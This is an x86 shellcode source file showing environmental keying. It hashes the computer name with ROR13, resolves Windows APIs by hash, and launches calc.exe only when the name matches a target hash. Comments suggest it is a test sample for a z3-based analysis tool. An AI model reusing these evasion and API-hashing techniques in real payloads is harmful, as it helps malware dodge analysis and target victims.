; keyed_host: environmental keying (T1480.001-style). Runs its payload only on
; the machine whose name hashes to TARGET_HASH (ROR13 over the ASCII name).
; The concrete brute-force solver cannot invert a hash loop; z3 can.
bits 32
start:
    cld
    mov ebp, esp
    sub esp, 0x60
    push HASH_GETCOMPUTERNAMEA
    call find_api
    mov dword [ebp-0x44], 0x30      ; nSize
    lea ecx, [ebp-0x44]
    push ecx
    lea ecx, [ebp-0x40]             ; name buffer
    push ecx
    call eax                        ; GetComputerNameA(buf, &size)
    lea esi, [ebp-0x40]
    xor edi, edi
.hash:
    xor eax, eax
    lodsb
    test al, al
    jz .done
    ror edi, 13
    add edi, eax
    jmp .hash
.done:
    cmp edi, TARGET_HASH
    jne .bail
    push HASH_WINEXEC
    call find_api
    push 0
    call .cmd
    db "calc.exe", 0
.cmd:
    call eax
.bail:
    push HASH_EXITPROCESS
    call find_api
    push 0
    call eax

%include "inc/resolve.inc"
